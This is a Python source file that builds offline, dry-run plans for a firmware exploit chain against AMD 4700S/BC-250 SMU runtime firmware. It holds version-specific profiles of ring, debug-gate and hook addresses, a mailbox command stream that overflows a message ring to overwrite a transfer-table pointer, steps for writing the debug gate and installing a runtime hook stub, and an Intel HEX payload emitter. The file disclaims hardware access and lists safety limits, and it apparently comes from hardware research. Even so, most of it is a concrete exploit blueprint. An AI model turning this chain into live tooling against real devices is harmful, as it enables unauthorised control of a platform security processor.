#!/usr/bin/env python3
"""Offline PSP/SMU runtime-unlock exploit planner for AMD 4700S profiles.

This tool models the public BC-250 BIOS3 Q2:0x23 runtime-chain exploit and the
C03 wake/RPC artifacts.  It intentionally has no PCI, MMIO, `/dev/mem`, driver,
mail box, SPI, BIOS, firmware, or process-invocation side effects.  Its output
is a version-specific plan: assertion report, staged command stream, combined
Intel HEX segments, and JSON state.  Explicitly do not flash anything.
"""

from __future__ import annotations

import argparse
import hashlib
import json
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any


ROOT = Path(__file__).resolve().parents[1]
OUT_DIR = ROOT / "extracted" / "patch-candidates" / "generic-psp-smn-runtime-unlock"


@dataclass(frozen=True)
class Profile:
    name: str
    pmfw_revision: str
    source_body: str
    source_body_sha256: str
    ring_base: int
    ring_pointer_slot: int
    tr_table_ptr: int
    debug_gate: int
    rpc_handler: int
    hook_address: int
    hook_original: tuple[int, ...]
    stub_address: int = 0x12000
    scratch_address: int = 0x12080
    payload_address: int = 0x12100
    ring_slots_per_queue: int = 30
    queue_count: int = 4
    deadzone_lower_bound: int | None = None

    @property
    def fake_ring_entry(self) -> int:
        return self.tr_table_ptr - 4

    @property
    def ring_target(self) -> int:
        return self.ring_base + 243 * 16

    @property
    def ring_index(self) -> int:
        return (self.fake_ring_entry - self.ring_base) // 16

    def validate(self) -> list[str]:
        problems: list[str] = []
        if (self.fake_ring_entry - self.ring_base) % 16:
            problems.append("transfer pointer slot is not ring aligned")
        if self.ring_index != 243:
            problems.append(f"expected ring index 243, got {self.ring_index}")
        if self.ring_target + 4 != self.tr_table_ptr:
            problems.append("derived ring target and transfer pointer disagree")
        if self.debug_gate & 3:
            problems.append("debug gate address is not dword aligned")
        return problems


PROFILES: dict[str, Profile] = {
    profile.name: profile
    for profile in (
        Profile(
            name="bc3",
            pmfw_revision="0.58.6.0",
            source_body=(
                "extracted/smu/body-bc3/"
                "SMU_OFFCHIP_FW~0x8_0.58.6.0.body.bin"
            ),
            source_body_sha256=(
                "5c805026581ace101ba43ef4d0f6b34354f4a61461a1c78d2fa6a335a53d9936"
            ),
            ring_base=0x18850,
            ring_pointer_slot=243,
            tr_table_ptr=0x19784,
            debug_gate=0x7B3C,
            rpc_handler=0x1BA5C,
            hook_address=0x1BA6E,
            hook_original=(0x8D, 0xA2, 0x22),
            deadzone_lower_bound=0x3054,
        ),
        Profile(
            name="c03",
            pmfw_revision="0.46.D.0",
            source_body=(
                "extracted/smu/body/"
                "SMU_OFFCHIP_FW~0x8_0.46.D.0.body.bin"
            ),
            source_body_sha256=(
                "4383bef3226d8ab63ab56a9e34845d47743ec63c0ea5d5c1e5f8b0aa401943cd"
            ),
            ring_base=0x184C0,
            ring_pointer_slot=243,
            tr_table_ptr=0x193F4,
            debug_gate=0x7AF4,
            rpc_handler=0x1BA50,
            hook_address=0x1BA62,
            hook_original=(0xAD, 0x02, 0xB2),
            deadzone_lower_bound=0x3104,
        ),
        Profile(
            name="board-046e",
            pmfw_revision="0.46.E.0",
            source_body=(
                "extracted/smu/body/"
                "SMU_OFFCHIP_FW~0x8_0.46.E.0.body.bin"
            ),
            source_body_sha256="unverified",
            ring_base=0x184D0,
            ring_pointer_slot=243,
            tr_table_ptr=0x19404,
            debug_gate=0x7AF4,
            rpc_handler=0x1BA50,
            hook_address=0x1BA62,
            hook_original=(0xAD, 0x02, 0xB2),
            deadzone_lower_bound=None,
        ),
        Profile(
            name="c06",
            pmfw_revision="0.46.10.0",
            source_body=(
                "extracted/smu/body/"
                "SMU_OFFCHIP_FW~0x8_0.46.10.0.body.bin"
            ),
            source_body_sha256="unverified",
            ring_base=0x184E0,
            ring_pointer_slot=243,
            tr_table_ptr=0x19414,
            debug_gate=0x7AF4,
            rpc_handler=0x1BA50,
            hook_address=0x1BA62,
            hook_original=(0xAD, 0x02, 0xB2),
            deadzone_lower_bound=None,
        ),
        Profile(
            name="c07",
            pmfw_revision="0.46.11.0",
            source_body=(
                "extracted/smu/body/"
                "SMU_OFFCHIP_FW~0x8_0.46.11.0.body.bin"
            ),
            source_body_sha256="unverified",
            ring_base=0x184E0,
            ring_pointer_slot=243,
            tr_table_ptr=0x19414,
            debug_gate=0x7AF4,
            rpc_handler=0x1BA50,
            hook_address=0x1BA62,
            hook_original=(0xAD, 0x02, 0xB2),
            deadzone_lower_bound=None,
        ),
        Profile(
            name="c0a",
            pmfw_revision="0.46.12.0",
            source_body=(
                "extracted/smu/body/"
                "SMU_OFFCHIP_FW~0x8_0.46.12.0.body.bin"
            ),
            source_body_sha256="unverified",
            ring_base=0x18500,
            ring_pointer_slot=243,
            tr_table_ptr=0x19434,
            debug_gate=0x7AF4,
            rpc_handler=0x1BA98,
            hook_address=0x1BAAA,
            hook_original=(0xAD, 0x02, 0xB2),
            deadzone_lower_bound=None,
        ),
    )
}


# The 4700S GPU transition operation encoded from the BC P5 firmware study.
# These are symbolic transactions; emitting them deliberately does not execute
# them.  A hardware backend is absent by design in this research-phase tool.
GPU_WAKE_TRANSACTIONS = [
    {
        "phase": "prepare",
        "bc_p5_calls": [
            {"helper": 0x024594},
            {"helper": 0x024878},
            {
                "helper": 0x023A64,
                "args": [0x19],
                "bc_p5_root": 0x011244,
                "bc_p5_root_offset": 0x3A0,
            },
        ],
        "c03_equivalents": {
            "0x024594": {
                "helper": 0x023A44,
                "length": 739,
                "call_shape": "31 calls to the platform selector writer",
                "confidence": "strong structural match; same mnemonic/control stream, pools rebased",
            },
            "0x024878": {
                "helper": 0x023D28,
                "length": 147,
                "call_shape": "two platform-specific completions",
                "confidence": "strong structural match; same mnemonic/control stream, pools rebased",
            },
            "0x023A64": {
                "helper": 0x022F14,
                "length": 55,
                "call_shape": "exact normalized mnemonic sequence",
                "confidence": "structural helper; C03 primary preparation does not call it directly",
                "argument_source": "unresolved for C03; do not reuse BC root 0x011244",
            },
        },
        "calls": [
            {"helper": 0x023A44, "equivalent_to": 0x024594},
            {"helper": 0x023D28, "equivalent_to": 0x024878},
            {
                "helper": 0x022F14,
                "equivalent_to": 0x023A64,
                "args": [0x19],
                "src_address": "C03_ARGUMENT_SOURCE_UNRESOLVED",
                "note": "exists in C03 but is absent from C03's primary preparation path",
            },
        ],
    },
    {
        "phase": "handshake",
        "transactions": [
            {"kind": "smu_local_write32", "address": 0x0100B00C, "value": 0x75767570, "fabric": 0x0900B00C},
            {"kind": "smu_local_rmw_setbits", "address": 0x0100B034, "mask": 1, "fabric": 0x0900B034},
            {"kind": "poll_bits", "address": 0x0100B034, "mask": 2, "condition": "nonzero", "bound": 65536},
        ],
    },
    {
        "phase": "post_handshake_enables",
        "transactions": [
            {"kind": "smu_local_write32", "address": 0x0100B004, "value": 1, "fabric": 0x0900B004},
            {"kind": "smu_local_write32", "address": 0x0100B008, "value": 1, "fabric": 0x0900B008},
            {"kind": "smu_local_write32", "address": 0x0100B2E0, "value": 0xF, "fabric": 0x0900B2E0},
            {"kind": "call_helper", "function": 0x1F678, "args": [1, 0]},
            {
                "kind": "assert_context_bit",
                "object": "a2 + 0x138",
                "bit": 0,
                "reason": "indicates first WGP/context instance is enabled",
            },
        ],
    },
    {
        "phase": "rlc_golden_timestamp_sync",
        "transactions": [
            {"kind": "bar5_read32", "address": 0x5AC1C, "semantics": "SoC golden TSC high word"},
            {"kind": "bar5_read32", "address": 0x5AC20, "semantics": "SoC golden TSC low word"},
            {"kind": "add64_with_carry", "augend": [0x5AC20, 0x5AC1C], "addend": 2},
            {"kind": "bar5_write32", "address": 0x3EDE4, "semantic": "mmRLC_GTS_OFFSET_LSB"},
            {"kind": "bar5_write32", "address": 0x3EDE8, "semantic": "mmRLC_GTS_OFFSET_MSB"},
        ],
    },
    {
        "phase": "gc_gfxhub_credit_setup",
        "loop_count": 16,
        "iteration_transactions": [
            {
                "kind": "bar5_rmw_insert",
                "address": 0x01130800,
                "offset": 0,
                "width": 8,
                "expression": "loop_index_i",
                "comment": "target selector",
            },
            {
                "kind": "bar5_rmw_insert",
                "address": 0x01109DCC,
                "offset": 24,
                "width": 7,
                "value": 0,
                "mask_literal": 0x7F000000,
                "comment": "first credit byte",
            },
            {
                "kind": "bar5_rmw_insert",
                "address": 0x01109DD4,
                "offset": 24,
                "width": 7,
                "value": 1,
                "mask_literal": 0x7F000000,
                "comment": "second credit byte",
            },
            {
                "kind": "bar5_rmw_insert",
                "address": 0x01109DD8,
                "offset": 23,
                "width": 7,
                "value": 2,
                "mask_literal": 0x3F800000,
                "comment": "miscellaneous credit byte; physical 13fd accessibility still unverified",
            },
        ],
    },
]


def expand_credit_setup() -> list[dict[str, Any]]:
    """Expand the 16-target credit loop into its 64 concrete transactions.

    Target-selector uses a direct dword write of the loop index.  The three
    credit registers use read-modify-write with the objective's masks, inserting
    constant bytes 0, 1 and 2 at their documented positions.
    """
    transactions: list[dict[str, Any]] = []
    for index in range(16):
        transactions.append(
            {
                "kind": "bar5_write32",
                "address": 0x01130800,
                "value": index,
                "mask_literal": 0x000000FF,
                "comment": f"iteration {index}: target selector",
            }
        )
        for address, offset, width, byte in (
            (0x01109DCC, 24, 7, 0),
            (0x01109DD4, 24, 7, 1),
            (0x01109DD8, 23, 7, 2),
        ):
            mask_literal = 0x7F000000 if width == 7 and offset == 24 else 0x3F800000
            transactions.append(
                {
                    "kind": "bar5_rmw_insert",
                    "address": address,
                    "offset": offset,
                    "width": width,
                    "value": byte,
                    "mask_literal": mask_literal,
                    "comment": f"iteration {index}",
                }
            )
    assert len(transactions) == 64
    return transactions


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


class MailboxStreamBuilder:
    """Deterministic Q2:0x23 command-stream model of the upstream ring bug."""

    SUBQUEUE_FILL_COMMAND = 0x01000004
    POINTER_ARM_COMMAND = 0x01000001

    def __init__(self, profile: Profile):
        self.profile = profile
        self.subqueue4_cursor = 0
        self.operations: list[dict[str, Any]] = []

    def _append(self, arguments: list[Any]) -> None:
        self.operations.append(
            {
                "queue": 2,
                "message": 0x23,
                "arguments": arguments,
                "expect_status": 0x01,
            }
        )

    def overwrite_transfer_table_pointer(self, value: Any) -> None:
        fill_count = self.profile.ring_slots_per_queue - self.subqueue4_cursor
        if fill_count < 0:
            raise ValueError("subqueue 4 cursor exceeded ring size")
        for _ in range(fill_count):
            self._append([0, 0, 0, self.SUBQUEUE_FILL_COMMAND])
        self._append([self.profile.ring_index, 0, 0, self.SUBQUEUE_FILL_COMMAND])
        self._append([0, 0, value, self.POINTER_ARM_COMMAND])
        self.subqueue4_cursor = 2

    def planned_reads(self) -> list[dict[str, Any]]:
        """Expose the exact dead-zone reads needed before choosing P."""
        if self.profile.deadzone_lower_bound is None:
            return []
        upper_start = self.profile.debug_gate - 72
        lower_stop = self.profile.deadzone_lower_bound - 72
        return [
            {
                "primitive": "smu_read_words",
                "address": address,
                "words": 18,
            }
            for address in range(upper_start, lower_stop, -72)
        ]


def solve_dead_zone(chunks: dict[int, bytes], lower_bound: int | None = None) -> int:
    """Faithfully model the upstream cumulative-buffer dead-zone scan.

    ``chunks`` keys are the 72-byte read bases from high to low.  Candidates are
    dword-aligned, begin no later than ``max_chunk + 72 - 32``, stop at
    ``max(lower_bound, chunk_base + 0x1c)``, and require 32 zero bytes.  The
    buffer is prepended for each lower chunk so cross-boundary candidates behave like
    the source implementation.
    """
    if not chunks:
        raise ValueError("no dead-zone chunks were supplied")
    addresses = sorted(chunks, reverse=True)
    if any(current - following != 72 for current, following in zip(addresses, addresses[1:])):
        raise ValueError("dead-zone chunks must be contiguous descending 72-byte reads")
    debug_gate = addresses[0] + 72
    floor = addresses[-1] if lower_bound is None else lower_bound
    buffer = b""
    anchor = None
    for address in addresses:
        payload = chunks[address]
        if len(payload) != 72:
            raise ValueError("each dead-zone chunk must contain exactly 18 words")
        buffer = payload + buffer
        anchor = address
        candidate_floor = max(floor, address + 0x1C)
        for candidate in range(debug_gate - 0x20, candidate_floor - 1, -4):
            start = candidate - 0x1C
            end = candidate + 0x20
            if start < anchor or end > anchor + len(buffer):
                continue
            if not any(buffer[start - anchor:end - anchor]):
                return candidate
    raise ValueError("no 32-byte zero region found in supplied chunks")

def load_candidate_bundle(c03_dir: Path | None = None) -> list[tuple[int, bytes]]:
    bundle_dir = c03_dir or (ROOT / "extracted/patch-candidates/c03-rpc-volatile/wake-stage-sideband-clear-bundle")
    hex_path = bundle_dir / "c03_wake_runtime_segments.hex"
    segments: list[tuple[int, bytes]] = []
    segment_base = 0
    for raw_line in hex_path.read_text().splitlines():
        if not raw_line.startswith(":"):
            continue
        record = bytes.fromhex(raw_line[1:])
        length = record[0]
        offset = int.from_bytes(record[1:3], "big")
        kind = record[3]
        data = record[4:4 + length]
        if len(data) != length or (sum(record) & 0xFF) != 0:
            raise ValueError(f"malformed Intel HEX record in {hex_path}: {raw_line}")
        if kind == 0:
            segments.append((segment_base + offset, data))
        elif kind == 2:
            segment_base = int.from_bytes(data, "big") << 4
        elif kind == 1:
            break
    if not segments:
        raise ValueError(f"empty bundle: {hex_path}")
    return segments


def combine_intel_hex(segments: list[tuple[int, bytes]], segment_base: int = 0x10000) -> str:
    def record(offset: int, kind: int, payload: bytes) -> str:
        raw = bytes([len(payload)]) + offset.to_bytes(2, "big") + bytes([kind]) + payload
        return ":" + raw.hex().upper() + f"{(-sum(raw)) & 0xFF:02X}"

    lines = [record(0, 2, (segment_base >> 4).to_bytes(2, "big"))]
    for address, data in segments:
        if address < segment_base or address + len(data) > segment_base + 0x10000:
            raise ValueError(f"segment {address:#x}..{address + len(data):#x} does not fit {segment_base:#x} window")
        for cursor in range(0, len(data), 16):
            lines.append(record(address - segment_base + cursor, 0, data[cursor:cursor + 16]))
    lines.append(record(0, 1, b""))
    return "\n".join(lines) + "\n"


def exploit_primitives(profile: Profile) -> list[dict[str, Any]]:
    """Produce the staged exploit primitive steps as explicit plan objects."""
    return [
        {
            "step": 1,
            "primitive": "preflight",
            "operations": [
                {"kind": "alive_check", "queue": 0, "expect": "SMU_RETURN_OK"},
                {"kind": "queue2_message", "message": 0x03, "notes": "driver interface version check"},
                {"kind": "assert_image_hash", "source_body": profile.source_body, "sha256": profile.source_body_sha256},
            ],
        },
        {
            "step": 2,
            "primitive": "q2_0x23_counter_overflow",
            "arguments": {
                "fill_pattern": [0, 0, 0, ((1 << 24) | 4)],
                "overwrite_arguments": [profile.ring_index, 0, 0, ((1 << 24) | 4)],
                "arm_arguments": [0, 0, "P-0x1C", ((1 << 24) | 1)],
                "notes": "P is chosen dynamically from a runtime dead-zone below the debug gate.",
            },
            "state": {
                "next_subqueue4_cursor": 2,
                "result": "the next Q2:0x23 subqueue-1 entry writes profile.pointer slot",
            },
            "derivation": {
                "fake_ring_entry": profile.fake_ring_entry,
                "transfer_pointer_slot": profile.tr_table_ptr,
                "ring_base_plus_243": profile.ring_target,
            },
        },
        {
            "step": 3,
            "primitive": "q2_0x0a_transfer_table_walk",
            "messages": [
                {"subop": 0x00, "purpose": "engine/key-window reset"},
                {"subop": 0x23, "fields": ["physical_hi", "physical_lo", 8, "key=P_ORIGINAL_CONTEXT"], "purpose": "DRAM to fake-header"},
                {"subop": 0x14, "fields": ["physical_hi", "physical_lo", 8], "purpose": "read-back"},
                {"subop": 0x23, "fields": ["physical_hi", "physical_lo", 1, "key=PROFILE_NEW_ENTRY_KEY"], "purpose": "write one dword debug gate"},
            ],
            "critical_invariants": [
                "memory-backed DMA destination page",
                "read back staged fake table before arming second table pointer",
                "only one dword transferred when writing the debug gate",
                "preserve original walk table pointer before overwrite",
            ],
            "values": {
                "fake_entry_key": 0x13,
                "new_entry_key": 0x37,
                "new_entry_address": profile.debug_gate - 4,
            },
        },
        {
            "step": 4,
            "primitive": "verify_secure_cluster_open",
            "messages": [
                {"queue": 3, "message": 0x2A, "argument": "PROBE_SMN_ADDRESS", "accept": "any status except 0xFD"},
            ],
            "notes": "If 0xFD remains, cold-cycle and begin from verified stock state.  Do not brute-force.",
        },
        {
            "step": 5,
            "primitive": "runtime_hook_install_via_secured_writes",
            "segments": [
                {
                    "address": profile.stub_address,
                    "purpose": "RPC stub / Scratch ABI",
                    "source": "public BC BIOS3 stub, C03 specific translation required",
                },
                {
                    "address": profile.payload_address,
                    "purpose": "specialized host-controlled request/response function",
                },
                {
                    "address": profile.hook_address,
                    "purpose": "redirect Q3 0x22 invalid selector path to the stub",
                },
            ],
            "warnings": [
                "Do not patch persistent SPI firmware or any signed image.",
                "Runtime writes must be preceded by an undisturbed stock dump and an independently proven readback primitive.",
            ],
        },
    ]


def generic_mock_smn_response(topology_seed: int) -> dict[str, Any]:
    """Return a deterministic read-only emulation oracle; never touch real HW."""
    response = (topology_seed * 0x9E3779B97F4A7C15) & 0xFFFFFFFFFFFFFFFF
    return {"answer": response, "manner": "readonly pseudo-random"}


def build(profile_name: str, mock: bool) -> dict[str, Any]:
    profile = PROFILES[profile_name]
    problems = profile.validate()
    if problems:
        raise ValueError("; ".join(problems))

    segments: list[tuple[int, bytes]] = []
    bundle_sources: dict[str, Any] = None
    stream_builder = MailboxStreamBuilder(profile)
    stream_builder.overwrite_transfer_table_pointer("P-0x1C")
    if profile.name == "c03":
        segments = load_candidate_bundle()
        bundle_sources = {"role": "C03 partial wake/RPC bundle", "note": "static candidate only"}
    else:
        segments = [(profile.hook_address, bytes(profile.hook_original))]  # placeholder metadata
        bundle_sources = {"role": "placeholder; no reusable artifact yet", "skipped": True}

    descriptor = {
        "artifact_kind": "offline vulnerability profile and runtime exploit plan",
        "execution_mode": "planner/dry-run only; no hardware operations",
        "safety_policy": [
            "no SPI flash",
            "no BIOS image modification",
            "no persistence beyond SMU SRAM",
            "requires an externally verified original runtime state before invoking",
            "stop on unexpected signature, permissions, or hash mismatch",
            "revert/cold-cycle plan required before live execution",
        ],
        "profile": asdict(profile),
        "derived": {
            "fake_ring_entry": profile.fake_ring_entry,
            "ring_index": profile.ring_index,
            "ring_target": profile.ring_target,
            "new_entry_address": profile.debug_gate - 4,
        },
        "chain": exploit_primitives(profile),
        "mailbox_stream": {
            "artifact_kind": "symbolic dry-run command stream",
            "subqueue4_cursor_after_each_arm": 2,
            "operations": stream_builder.operations,
            "arm_example_first_pass": {
                "call": "overwrite_transfer_table_pointer('P-0x1C')",
                "meaning": "points Q2:0x0A walk table at a zero hole one entry below P",
            },
            "deadzone_planned_reads": stream_builder.planned_reads(),
            "deadzone_lower_bound": profile.deadzone_lower_bound,
            "deadzone_boundary_note": (
                "0x3054 is the proven BC BIOS3 bound. C03 uses its own decoded-text "
                "boundary 0x3104; other 4700S profiles remain unported."
            ),
        },
        "gpu_transition_targets": GPU_WAKE_TRANSACTIONS,
        "expanded_credit_transactions": expand_credit_setup(),
        "bundle": bundle_sources,
        "mock_topology_probe": generic_mock_smn_response(0x13FE) if mock else None,
        "open_validation_items": [
            "confirm profile source body hash with an external manifest",
            "derive live P dead-zone safely from a bounded SRAM read sweep",
            "compare runtime queue state against an untouched stock boot profile",
            "validate exact 4700S wake helper equivalents at profile-level disassembly",
            "provide timeout and register restoration policy for every HW transition",
        ],
    }
    return descriptor


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--profile", choices=sorted(PROFILES), required=True)
    parser.add_argument("--mock", action="store_true", help="enable strictly local deterministic emulated probes")
    parser.add_argument("--out", type=Path, default=OUT_DIR)
    namespace = parser.parse_args()

    try:
        plan = build(namespace.profile, namespace.mock)
    except FileNotFoundError as exc:
        parser.error(str(exc))
    except ValueError as exc:
        parser.error(str(exc))

    namespace.out.mkdir(parents=True, exist_ok=True)
    plan_json_path = namespace.out / f"{namespace.profile}_exploit_plan.json"
    plan_json_path.write_text(json.dumps(plan, indent=2) + "\n")
    if namespace.profile == "c03":
        segments = load_candidate_bundle()
        intel_hex = combine_intel_hex(segments)
        hex_path = namespace.out / f"{namespace.profile}_runtime_segments.hex"
        hex_path.write_text(intel_hex)
        plan["runtime_segments_intel_hex"] = str(hex_path.relative_to(ROOT))
        plan_json_path.write_text(json.dumps(plan, indent=2) + "\n")
    print(json.dumps({
        "profile": namespace.profile,
        "plan": str(plan_json_path.relative_to(ROOT)),
        "mode": "dry_run",
        "safe_to_flash": False,
    }, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
